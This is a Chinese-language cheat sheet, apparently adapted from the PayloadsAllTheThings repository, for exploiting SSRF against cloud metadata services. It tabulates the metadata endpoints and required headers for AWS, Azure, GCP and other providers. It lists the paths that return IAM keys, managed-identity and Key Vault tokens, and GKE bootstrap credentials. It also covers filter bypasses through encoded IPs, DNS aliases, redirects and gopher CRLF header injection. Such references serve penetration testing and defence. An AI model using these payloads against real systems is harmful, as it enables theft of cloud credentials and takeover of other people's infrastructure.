> derived_from: swisskyrepo/PayloadsAllTheThings@08ea40e77db3f42ef8f20c65196f3936a19b6c86
> license: MIT

# IMDS 端点矩阵

云元数据服务的差异集中在三点：**端点**、**必需请求头**、**版本行为**。第一点决定 SSRF 能不能直连，第二点决定纯 GET 型 SSRF 是否够用，第三点决定同一次探测在 v1/v2 之间的成败。

## 使用顺序

先判断目标在哪种运行时里：EC2 上先试 v1，401 再换 v2 取 token；Azure 与 GCP 一律先带必需头，因为缺头返回的是 400/403 而不是空响应，容易被误判成端点不可达。容器里先看环境变量有没有任务角色 URI，它通常比元数据端点更短、权限也更容易验证。最后才走 etcd 与 Docker Engine API，这两条属于内网横向，不是元数据泄露。

## 按提供方对照

| 提供方 | 端点 | 必需请求头 | 关键行为 |
|---|---|---|---|
| AWS EC2（v1） | `http://169.254.169.254/latest/meta-data/` | 无 | 单次 GET 即可读；启用 v2 强制后返回 401 |
| AWS EC2（v2） | 同上，先 `PUT /latest/api/token` | `X-aws-ec2-metadata-token` | token TTL 1–21600 秒；`X-aws-ec2-metadata-token-ttl-seconds` 控制 |
| AWS EC2（IPv6） | `http://[fd00:ec2::254]/latest/meta-data/` | 同 v1/v2 | v6-only 子网中 v4 端点不可达时必须用 |
| AWS ECS 任务角色 | `http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` | 无 | URI 从容器环境变量取；拿到即任务角色凭证 |
| AWS Lambda runtime | `http://localhost:9001/2018-06-01/runtime/invocation/next` | 无 | 拉到调用事件与上下文 |
| Azure VM | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` | `Metadata: true` | 缺头返回 400；托管标识 token 走 `/metadata/identity/oauth2/token` |
| GCP CE | `http://metadata.google.internal/computeMetadata/v1/` | `Metadata-Flavor: Google` | 缺头返回 403；`?recursive=true` 一次拉全树 |
| GCP（旧 beta） | `http://metadata.google.internal/computeMetadata/v1beta1/` | 历史上可免头 | 版本已收敛，仅作历史对照 |
| 阿里云 | `http://100.100.100.200/latest/meta-data/` | 无 | 结构接近 AWS，路径名不同 |
| Oracle Cloud | `http://192.0.0.192/latest/` | 无 | 另有 `/latest/user-data/`、`/latest/attributes/` |
| DigitalOcean | `http://169.254.169.254/metadata/v1.json` | 无 | 一次请求返回全部元数据 |
| Hetzner | `http://169.254.169.254/hetzner/v1/metadata` | 无 | 多租户共享 IP，靠路径前缀区分 |
| OpenStack | `http://169.254.169.254/openstack` | 视部署 | 版本与 EC2 兼容层并存 |
| Kubernetes etcd | `http://127.0.0.1:2379/v2/keys/?recursive=true` | 无 | v2 无 auth 时可读全部键；v3 用 `etcdctl get --prefix` |
| Docker Engine API | `http://127.0.0.1:2375/v1.24/containers/json` 或 `--unix-socket /var/run/docker.sock` | 无 | 能连即等价宿主控制 |

## 高价值路径

- AWS：`/latest/meta-data/iam/security-credentials/` 列角色名，追加角色名取 `AccessKeyId`/`SecretAccessKey`/`Token`；`/latest/user-data` 常含启动脚本与明文口令；`/latest/dynamic/instance-identity/document` 给出 accountId 与 region，用于确定后续 CLI 的调用参数。
- Azure：`/metadata/identity/oauth2/token?resource=https://management.azure.com/` 换 ARM token；`resource=https://vault.azure.net` 换 Key Vault token。
- GCP：`/instance/service-accounts/default/token` 换 access token；`/project/attributes/ssh-keys` 读项目级 SSH 公钥；`/instance/attributes/kube-env` 在 GKE 节点上常含引导凭证。
- ECS：`/proc/self/environ` 里读 `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI`，再拼 `169.254.170.2`。

## SSRF 侧的四种变体

1. **IP 编码绕过**：点分十进制溢出、无点十进制、点分/无点十六进制、点分八进制、`[::ffff:a9fe:a9fe]` 压缩 IPv6、`[0:0:0:0:0:ffff:169.254.169.254]` 展开形式。用于目标只做字符串黑名单匹配 `169.254.169.254` 的场景。
2. **DNS 名称**：`instance-data`、`metadata.google.internal`、`metadata`，或自建解析到 `169.254.169.254` 的域名，用于绕过 IP 字面量过滤。
3. **302 跳转**：外部可控跳转把请求导向元数据端点，绕过只校验首个 URL 的实现。
4. **gopher 构造请求头**：Azure/GCP 必需头无法通过普通 GET 注入时，用 `gopher://` 手工拼 `Metadata: true`、`Metadata-Flavor: Google`，注意 CRLF 编码（`%0d%0a`）。

## 判定与误报

- 证明：响应体是元数据服务的原生结构（AWS 是纯文本行、Azure 是 JSON、GCP 是文本/JSON），且取到的凭证能回验（`aws sts get-caller-identity`、`az account show`）。
- 误报：401/403/400；只返回主机名一类无敏感字段；返回 HTML 说明命中了 WAF 或代理的伪造页；token 已过期且无法续。
- 需要标注的限制：拿到 token 但 scope 只涵盖 `logging.write` 这类低权 API 时，按实际可调用动作定级，不按「拿到云凭证」笼统定性。
